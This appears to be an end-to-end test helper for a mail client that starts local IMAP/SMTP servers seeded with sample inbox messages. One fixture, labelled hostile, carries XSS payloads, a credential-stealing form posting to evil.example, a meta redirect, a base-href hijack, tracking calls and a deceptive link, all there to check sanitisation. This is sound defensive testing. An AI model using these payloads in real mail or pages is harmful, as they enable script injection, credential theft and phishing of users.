/**
 * The mail spec's IMAP and SMTP servers, in a Bun process of their own (Playwright runs specs in
 * Node, and the servers are the Bun test helpers of `components/mail`):
 * `bun e2e/support/mail-servers.ts <ports file>`. Once both listen it writes their ports, and the
 * port of a small control server, to the ports file: `GET /received` lists what SMTP took, and
 * `POST /drop-next` makes SMTP drop the connection after taking the next message.
 */
import { withParts } from "../../../../components/mail/test/support/fixtures.ts"
import { raw, startImap, startSmtp } from "../../../../components/mail/test/support/servers.ts"

const portsFile = process.argv[2]
if (portsFile === undefined) throw new Error("usage: bun e2e/support/mail-servers.ts <ports file>")

const hoursAgo = (hours: number) => new Date(Date.now() - hours * 3_600_000)

/** An inbox someone could have: people, a conversation, notifications, a newsletter, a file. */
const inbox = () => [
  {
    raw: raw({
      id: "roadmap-1@northwind.example",
      from: "Lucía Fernández <lucia@northwind.example>",
      subject: "Q1 roadmap review: notes and next steps",
      date: hoursAgo(30),
      text: "Hi Alice,\n\nThanks for joining the review. The short version: search moves to Q2, the mobile app stays in Q1, and we owe Finance a cost estimate by Friday.\n\nCan you own the estimate?\n\nLucía",
    }),
    flags: ["\\Seen"],
  },
  {
    raw: raw({
      id: "roadmap-2@northwind.example",
      from: "Tomás Rivera <tomas@northwind.example>",
      subject: "Re: Q1 roadmap review: notes and next steps",
      date: hoursAgo(6),
      inReplyTo: "roadmap-1@northwind.example",
      references: ["roadmap-1@northwind.example"],
      text: "Adding to Lucía's notes: the design review for the mobile app is on Tuesday at 10:00.\n\nOn Monday, Lucía Fernández wrote:\n> Thanks for joining the review. The short version: search moves to Q2.\n> Can you own the estimate?",
    }),
  },
  {
    raw: raw({
      id: "pr-482@github.example",
      from: "GitHub <notifications@github.example>",
      subject: "[audit/audit] Fix calendar time zone drift (PR #482)",
      date: hoursAgo(4),
      html: '<p><b>@mia</b> requested your review on <a href="https://github.example/audit/audit/pull/482">#482</a>.</p><p>Events created across a daylight-saving change no longer shift by an hour.</p><blockquote type="cite">Fixes #470</blockquote>',
      text: "@mia requested your review on #482.",
    }),
  },
  {
    raw: raw({
      id: "lunch@priya.example",
      from: "Priya Natarajan <priya@priya.example>",
      subject: "Lunch on Thursday?",
      date: hoursAgo(3),
      text: "There's a new ramen place by the office. 12:30?",
    }),
  },
  {
    raw: raw({
      id: "weekly@figma.example",
      from: "Figma <news@figma.example>",
      subject: "What's new: variables in prototypes",
      date: hoursAgo(26),
      html: '<table width="100%" style="background:#f5f5f5"><tr><td style="padding:24px"><img src="https://images.figma.example/hero.png" width="560" alt="Variables in prototypes"><h1 style="font-family:sans-serif">Variables in prototypes</h1><p style="font-family:sans-serif;color:#333">Prototype with real data, conditions and math.</p><p><a href="https://figma.example/whats-new" style="background:#0d99ff;color:#fff;padding:8px 16px;border-radius:6px;text-decoration:none">See what\'s new</a></p></td></tr></table>',
      text: "Variables in prototypes",
    }),
    flags: ["\\Seen"],
  },
  { raw: withParts("report@example.org", "Quarterly report"), flags: [] as Array<string> },
  {
    raw: raw({
      id: "statement@bank.example",
      from: "Banco Horizonte <no-reply@bank.example>",
      subject: "Your December statement is ready",
      date: hoursAgo(50),
      text: "Your statement for account ending 4821 is ready in online banking.",
    }),
    flags: ["\\Seen"],
  },
  {
    raw: raw({
      id: "hello@example.org",
      from: "Bob <bob@example.org>",
      subject: "Hello pineapple",
      date: hoursAgo(1),
      text: "First draft of the pineapple plan is in the shared folder. Tell me what you think.",
    }),
  },
]

/** Mail written to attack the reader: none of it may run, load or show as markup. */
const hostile = () => [
  {
    raw: raw({
      id: "xss-1@evil.example",
      from: '"<svg onload=parent.__xss=1>" <mallory@evil.example>',
      subject: "<img src=x onerror=parent.__xss=1> Invoice overdue",
      date: hoursAgo(48),
      html: [
        "<script>parent.__xss = 1</script>",
        '<img src="x" onerror="parent.__xss = 1">',
        "<svg><script>parent.__xss = 1</script></svg>",
        '<a id="js" href="javascript:parent.__xss = 1">Pay now</a>',
        '<iframe src="javascript:parent.__xss = 1"></iframe>',
        '<object data="https://evil.example/x.swf"></object>',
        '<form action="https://evil.example/steal"><input name="password"></form>',
        '<meta http-equiv="refresh" content="0;url=https://evil.example">',
        '<base href="https://evil.example/">',
        "<style>@import url(https://evil.example/x.css); body { background: url(javascript:parent.__xss=1) }</style>",
        '<div style="background-image:url(https://evil.example/track.gif)">Your invoice is overdue.</div>',
        '<a href="https://evil.example/login">https://bank.example/login</a>',
      ].join(""),
      text: "Your invoice is overdue.",
    }),
    flags: ["\\Seen"],
  },
]

/**
 * Hoodiecrow keeps a message as a binary string: UTF-8 text (names like "Lucía") goes in as its
 * bytes, as it arrives over the wire.
 */
const wire = (message: string) => Buffer.from(message, "utf8").toString("binary")

const imap = await startImap({
  // Received when they say they were sent, as most mail is.
  inbox: [...inbox(), ...hostile()].map((message) => ({
    ...message,
    raw: wire(message.raw),
    internaldate: new Date(/^Date: (.+)$/m.exec(message.raw)?.[1] ?? Date.now()),
  })),
})
const smtp = await startSmtp(true)
const control = Bun.serve({
  port: 0,
  hostname: "127.0.0.1",
  fetch: (request) => {
    const { pathname } = new URL(request.url)
    if (pathname === "/received") return Response.json(smtp.received)
    if (pathname === "/drop-next" && request.method === "POST") {
      smtp.dropNext = 1
      return new Response(null, { status: 204 })
    }
    return new Response(null, { status: 404 })
  },
})
await Bun.write(
  portsFile,
  JSON.stringify({ 993: imap.port, 465: smtp.port, control: control.port }),
)

process.on("SIGTERM", () => {
  void Promise.all([imap.close(), smtp.close(), control.stop(true)]).finally(() => process.exit(0))
})
